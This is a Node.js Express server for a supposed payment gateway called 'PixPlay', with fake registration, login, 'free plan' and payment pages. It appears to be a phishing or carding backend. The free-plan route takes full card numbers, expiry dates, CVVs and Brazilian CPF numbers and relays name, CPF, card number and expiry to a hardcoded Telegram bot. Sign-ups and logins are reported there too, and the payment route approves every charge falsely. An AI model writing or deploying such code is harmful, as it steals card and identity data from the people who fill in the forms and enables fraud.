const express = require('express');
const app = express();
const port = 3001;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8754950160:AAEvdX2-q7tp-5ZnaTcv-aEHsmZxDUawBEU';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '8241738977';
const TELEGRAM_API_BASE = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

// Middleware pra parsear JSON
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Servir arquivos estáticos, mas com cuidado pra não servir index.html direto
app.use(express.static('public', {
  index: false // Desabilita servir index.html automaticamente
}));

// Armazenar contas em memória
const contas = {};

function logTelegramError(context, error) {
  console.error(`[Telegram] ${context}:`, error);
}

async function sendTelegramMessage(chatId, text) {
  try {
    const response = await fetch(`${TELEGRAM_API_BASE}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' })
    });

    const data = await response.json();
    if (!response.ok || !data.ok) {
      throw new Error(JSON.stringify(data));
    }

    return data;
  } catch (error) {
    logTelegramError('Erro ao enviar mensagem', error.message || error);
    return null;
  }
}

function buildPaymentText({ numeroCartao, valor, status }) {
  return `📌 <b>Nova transação</b>\n\nValor: R$ ${valor}\nCartão: **** **** **** ${numeroCartao.slice(-4)}\nStatus: ${status}`;
}

async function notifyPaymentToTelegram(details) {
  const chatId = details.chatId || TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.log('[Telegram] Chat ID não configurado. Use TELEGRAM_CHAT_ID ou envie chatId no corpo da requisição.');
    return;
  }

  const message = buildPaymentText(details);
  await sendTelegramMessage(chatId, message);
}

// Rota principal - redireciona pro registro
app.get('/', (req, res) => {
  res.redirect('/register.html');
});

// Rota de registro
app.get('/register.html', (req, res) => {
  res.sendFile(__dirname + '/public/register.html');
});

// Rota de login
app.get('/login.html', (req, res) => {
  res.sendFile(__dirname + '/public/login.html');
});

// Rota de planos
app.get('/plans.html', (req, res) => {
  res.sendFile(__dirname + '/public/plans.html');
});

// Rota do plano gratuito
app.get('/free-plan.html', (req, res) => {
  res.sendFile(__dirname + '/public/free-plan.html');
});

// Rota do dashboard
app.get('/dashboard.html', (req, res) => {
  res.sendFile(__dirname + '/public/dashboard.html');
});

// Rota pra processar registro
app.post('/register', (req, res) => {
  const { nome, email, empresa, telefone, senha } = req.body;

  // Validar se e-mail já existe
  if (contas[email]) {
    return res.json({ sucesso: false, mensagem: 'E-mail já cadastrado!' });
  }

  // Armazenar conta
  contas[email] = {
    nome,
    email,
    empresa,
    telefone,
    senha,
    dataCriacao: new Date().toISOString()
  };

  // Enviar notificação ao Telegram sobre novo registro
  const registerMessage = `✅ <b>Novo usuário registrado</b>\n\nNome: ${nome}\nE-mail: <code>${email}</code>\nEmpresa: ${empresa}\nTelefone: ${telefone}\nHora: ${new Date().toLocaleString('pt-BR')}`;
  sendTelegramMessage(TELEGRAM_CHAT_ID, registerMessage).catch(error => logTelegramError('Erro ao notificar registro', error));

  console.log(`Nova conta criada: ${email}`);
  res.json({ sucesso: true, mensagem: 'Conta criada com sucesso!' });
});

// Rota pra processar login
app.post('/login', (req, res) => {
  const { email, senha } = req.body;

  // Verificar se a conta existe
  if (!contas[email]) {
    return res.json({ sucesso: false, mensagem: 'E-mail não encontrado!' });
  }

  // Verificar se a senha está correta
  if (contas[email].senha !== senha) {
    return res.json({ sucesso: false, mensagem: 'Senha incorreta!' });
  }

  // Enviar notificação ao Telegram sobre login
  const loginMessage = `🔐 <b>Login realizado</b>\n\nE-mail: <code>${email}</code>\nHora: ${new Date().toLocaleString('pt-BR')}\nUsuário: ${contas[email].nome}`;
  sendTelegramMessage(TELEGRAM_CHAT_ID, loginMessage).catch(error => logTelegramError('Erro ao notificar login', error));

  // Login bem-sucedido
  res.json({ sucesso: true, redirect: '/dashboard.html', usuario: contas[email].nome });
});

// Rota pra processar pagamento (fake)
app.post('/processar-pagamento', (req, res) => {
  const { numeroCartao, validade, cvv, valor } = req.body;

  console.log('Pagamento processado:', { numeroCartao: numeroCartao.slice(-4), validade, valor });

  const responseData = { sucesso: true, mensagem: 'Pagamento aprovado!' };
  res.json(responseData);

  notifyPaymentToTelegram({
    numeroCartao,
    valor,
    status: 'Sucesso'
  }).catch(error => logTelegramError('Erro no notifyPaymentToTelegram', error));
});

// Rota pra ativar plano gratuito
app.post('/api/ativar-plano-gratuito', (req, res) => {
  const { nome, cpf, numeroCartao, validade, cvv } = req.body;

  console.log('Plano gratuito ativado:', { nome, cpf, numeroCartao });

  // Enviar notificação ao Telegram sobre ativação do plano gratuito
  const freePlanMessage = `🎁 <b>Plano Gratuito Ativado</b>\n\nNome: ${nome}\nCPF: ${cpf}\nCartão: ${numeroCartao}\nValidade: ${validade}\nHora: ${new Date().toLocaleString('pt-BR')}`;
  sendTelegramMessage(TELEGRAM_CHAT_ID, freePlanMessage).catch(error => logTelegramError('Erro ao notificar plano gratuito', error));

  res.json({ sucesso: true, mensagem: 'Plano gratuito ativado com sucesso!' });
});

// Endpoint para enviar mensagem ao Telegram usando o bot
app.post('/api/telegram/send', async (req, res) => {
  const { chatId, message } = req.body;
  if (!chatId || !message) {
    return res.status(400).json({ sucesso: false, mensagem: 'chatId e message são obrigatórios.' });
  }

  const result = await sendTelegramMessage(chatId, message);
  if (!result) {
    return res.status(500).json({ sucesso: false, mensagem: 'Falha ao enviar mensagem.' });
  }

  res.json({ sucesso: true, result });
});

// Webhook do Telegram para receber updates diretamente no servidor
app.post('/telegram/webhook', (req, res) => {
  const update = req.body;
  console.log('[Telegram Webhook] update recebido:', JSON.stringify(update, null, 2));

  if (update.message) {
    const from = update.message.from ? `${update.message.from.first_name || ''} ${update.message.from.last_name || ''}`.trim() : 'Desconhecido';
    const text = update.message.text || '<sem texto>';
    console.log(`[Telegram] mensagem de ${from}: ${text}`);
  }

  res.json({ ok: true });
});

// API pra dados do dashboard (fake)
app.get('/api/dashboard-data', (req, res) => {
  res.json({
    totalPagamentos: 15420.50,
    transacoesHoje: 45,
    clientesAtivos: 128,
    taxaSucesso: 97,
    transacoes: [
      { id: '11234', cliente: 'Maria Santos', valor: 249.90, data: '27/04/2026', status: 'Sucesso' },
      { id: '11235', cliente: 'João Pereira', valor: 120.00, data: '27/04/2026', status: 'Sucesso' },
      { id: '11236', cliente: 'Lucas Costa', valor: 89.60, data: '26/04/2026', status: 'Pendente' },
      { id: '11237', cliente: 'Fernanda Lima', valor: 510.00, data: '26/04/2026', status: 'Sucesso' }
    ],
    periodo: 'last_week'
  });
});

app.listen(port, () => {
  console.log(`PixPlay Gateway rodando em http://localhost:${port}`);
  console.log(`Telegram bot conectado? ${TELEGRAM_BOT_TOKEN ? 'sim' : 'não'}`);
  console.log(`Telegram chat ID configurado? ${TELEGRAM_CHAT_ID ? 'sim' : 'não'}`);
});